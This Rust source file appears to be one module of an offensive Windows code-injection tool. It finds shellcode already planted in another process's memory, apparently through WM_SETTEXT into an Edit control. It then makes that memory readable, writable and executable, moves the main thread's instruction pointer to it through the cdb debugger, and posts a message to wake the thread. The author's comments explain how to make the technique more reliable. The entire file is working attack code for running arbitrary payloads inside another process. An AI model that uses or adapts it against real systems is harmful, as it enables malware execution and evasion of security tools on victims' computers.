use crate::cdb::change_thread_rip;
use crate::thread_enum::get_main_thread_id;
use std::ffi::c_void;
use widestring::U16CString;
use windows::Win32::Foundation::{CloseHandle, GetLastError, HANDLE, LPARAM, WPARAM};
use windows::Win32::System::Diagnostics::Debug::ReadProcessMemory;
use windows::Win32::System::Memory::{
    MEM_COMMIT, MEM_PRIVATE, MEMORY_BASIC_INFORMATION, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE,
    PAGE_EXECUTE_WRITECOPY, PAGE_GUARD, PAGE_NOACCESS, PAGE_PROTECTION_FLAGS, PAGE_READONLY,
    PAGE_READWRITE, PAGE_WRITECOPY, VirtualProtectEx, VirtualQueryEx,
};
use windows::Win32::System::SystemInformation::{GetNativeSystemInfo, SYSTEM_INFO};
use windows::Win32::System::Threading::{
    OpenProcess, PROCESS_QUERY_INFORMATION, PROCESS_VM_OPERATION, PROCESS_VM_READ, Sleep,
};
use windows::Win32::UI::WindowsAndMessaging::{PostThreadMessageW, WM_NULL};

const CHUNK_SIZE: usize = 1024 * 1024;


// Function responsible to execute the full chain
// Some function calls are unneeded but usefully for debugging
// 1. Opens a handle to a process
// 2. Finds the Shellcode in the target process memory
// 3. Changes protection of that memory region to RWX, using only RX causes and application crash during my tests, maybe I missed something
// 4. Gets the main Thread ID
// 5. Changes the RIP of the give Thread
// 6. PostThreadMessageW to Wake up the thread that received the message this was added for consistency as without it made the technique less reliable
pub fn execute_shellcode(process_id: u32, shellcode: &mut Vec<u8>, cdb_path: U16CString) -> bool {
    let process_handle: HANDLE = unsafe {
        match OpenProcess(
            PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION,
            false,
            process_id,
        ) {
            Ok(h) => h,
            Err(e) => {
                println!("[-] OpenProcess failed: {e}");
                return false;
            }
        }
    };
    
    println!("[+] OpenProcess OK (handle = {:?})", process_handle);

    let bytes_to_copy: usize = shellcode.len().min(16);
    let mut signature: Vec<u8> = shellcode[..bytes_to_copy].to_vec();

    let mut result = find_pattern_in_remote_process(process_handle, &mut signature);
    if result == 0 {
        
        println!("[-] Signature not found, retrying with full shellcode");
        unsafe { Sleep(1000) };
        result = find_pattern_in_remote_process(process_handle, shellcode);
    }

    if result == 0 {
        println!("[-] Shellcode not found in process memory");
        return false;
    }

    let address: *const c_void = result as *const c_void;
    let shellcode_size: usize = shellcode.len();
    
    println!("[+] Shellcode found at address 0x{:x}", result);

    let mut mem_info: MEMORY_BASIC_INFORMATION = MEMORY_BASIC_INFORMATION::default();

    if unsafe {
        VirtualQueryEx(
            process_handle,
            Some(address),
            &mut mem_info,
            size_of::<MEMORY_BASIC_INFORMATION>(),
        )
    } != 0
    {
        println!(
            "[+] Region at {:p}: base={:p} size=0x{:X} state=0x{:X} protect=0x{:X} type=0x{:X}",
            address,
            mem_info.BaseAddress,
            mem_info.RegionSize,
            mem_info.State.0,
            mem_info.Protect.0,
            mem_info.Type.0
        );
    } else {
        
        println!(
            "[-] VirtualQueryEx failed: {:?} (continuing anyway)",
            unsafe { GetLastError() }
        );
    }

    let mut old_protection: PAGE_PROTECTION_FLAGS = PAGE_PROTECTION_FLAGS(0);
    
    println!(" \\___Changing Protection....");
    unsafe { Sleep(1000) }

    if unsafe {
        VirtualProtectEx(
            process_handle,
            address,
            shellcode_size,
            PAGE_EXECUTE_READWRITE,
            &mut old_protection,
        )
    }
    .is_err()
    {
        println!("[-] VirtualProtectEx failed: {:?}", unsafe {
            GetLastError()
        });
        let _ = unsafe { CloseHandle(process_handle) };
        return false;
    }
    
    println!(
        "[+] VirtualProtectEx OK: 0x{:x} size={}  old=0x{:x} new=0x{:x}\n",
        result, shellcode_size, old_protection.0, PAGE_EXECUTE_READWRITE.0
    );

    let Some(main_thread) = get_main_thread_id(process_id) else {
        eprintln!("[-] Could not find main thread for PID {process_id}");
        return false;
    };

    println!("[+] Found main thread ID {main_thread}");

    if !change_thread_rip(cdb_path, process_id, main_thread, address as usize, 30000) {
        println!("[-] Could not change thread rip via cdb");
        return false;
    }

    // cdb only redirects where the thread resumes in user mode. It is still parked in
    // GetMessage inside the kernel, so it takes a message for it to land on the shellcode.
    if let Err(e) = unsafe { PostThreadMessageW(main_thread, WM_NULL, WPARAM(0), LPARAM(0)) } {
        println!("[-] Could not wake thread {main_thread}: {e}");
        return false;
    }

    true
}

// WM_SETTEXT can leave the payload in more than one place. Besides the Edit
// control's real text buffer (a large heap region), the cross-process message
// marshaling transiently copies it onto the target thread's stack (a tiny,
// often single-page region). Redirecting RIP into that stack copy makes the
// thread's own stack grow through and corrupt the code, so it must never beat
// the real buffer. Collect candidates and prefer the one in the largest
// (and preferably multipage) region instead of returning the first match.
fn find_pattern_in_remote_process(process_handle: HANDLE, pattern: &mut Vec<u8>) -> usize {
    if pattern.is_empty() {
        return 0;
    }

    let mut sys_info: SYSTEM_INFO = SYSTEM_INFO::default();
    unsafe { GetNativeSystemInfo(&mut sys_info) };

    let min_addr: usize = sys_info.lpMinimumApplicationAddress as usize;
    let max_addr: usize = sys_info.lpMaximumApplicationAddress as usize;
    let page_size: usize = sys_info.dwPageSize as usize;
    let pattern_size: usize = pattern.len();

    let mut buffer: Vec<u8> = Vec::with_capacity(CHUNK_SIZE + pattern_size);
    let mut address: usize = min_addr;
    let mut mem_info: MEMORY_BASIC_INFORMATION = MEMORY_BASIC_INFORMATION::default();

    let mut best_addr: usize = 0;
    let mut best_size: usize = 0;
    let mut best_multipage: bool = false;

    while address < max_addr {
        unsafe {
            if VirtualQueryEx(
                process_handle,
                Some(address as *const c_void),
                &mut mem_info,
                size_of::<MEMORY_BASIC_INFORMATION>(),
            ) == 0
            {
                address += page_size;
                continue;
            }

            let region_base: usize = mem_info.BaseAddress as usize;
            let region_end: usize = region_base + mem_info.RegionSize;
            let region_size: usize = mem_info.RegionSize;

            let is_private: bool = mem_info.Type == MEM_PRIVATE;
            let is_committed: bool = mem_info.State == MEM_COMMIT;
            let is_readable: bool = (mem_info.Protect
                & (PAGE_READONLY
                    | PAGE_READWRITE
                    | PAGE_EXECUTE_READ
                    | PAGE_EXECUTE_READWRITE
                    | PAGE_WRITECOPY
                    | PAGE_EXECUTE_WRITECOPY))
                .0
                != 0;
            let is_guarded: bool = (mem_info.Protect & (PAGE_GUARD | PAGE_NOACCESS)).0 != 0;

            if is_private
                && is_committed
                && is_readable
                && !is_guarded
                && region_size >= pattern_size
            {
                let is_multipage: bool = region_size > page_size;
                let mut carry: usize = 0; // reset for every region
                let mut chunk_address: usize = region_base;

                while chunk_address < region_end {
                    let to_read: usize = CHUNK_SIZE.min(region_end - chunk_address);
                    buffer.resize(carry + to_read, 0);

                    let mut bytes_read: usize = 0;
                    let _ = ReadProcessMemory(
                        process_handle,
                        chunk_address as *const c_void,
                        buffer[carry..].as_mut_ptr() as *mut c_void,
                        to_read,
                        Some(&mut bytes_read),
                    );
                    if bytes_read == 0 {
                        break; // nothing readable here, move on to the next region
                    }

                    let total: usize = carry + bytes_read;

                    if let Some(i) = buffer[..total]
                        .windows(pattern_size)
                        .position(|w| w == pattern.as_slice())
                    {
                        let found = chunk_address - carry + i;

                        // A multipage region (the real heap buffer) always beats
                        // a single-page region
                        let better = best_addr == 0
                            || (is_multipage && !best_multipage)
                            || (is_multipage == best_multipage && region_size > best_size);
                        if better {
                            best_addr = found;
                            best_size = region_size;
                            best_multipage = is_multipage;
                        }
                    }

                    // Keep the tail so a pattern split across chunks is still found
                    let keep: usize = (pattern_size - 1).min(total);
                    buffer.copy_within(total - keep..total, 0);
                    carry = keep;

                    chunk_address += bytes_read;
                }
            }

            address = region_end;
        }
    }

    best_addr
}
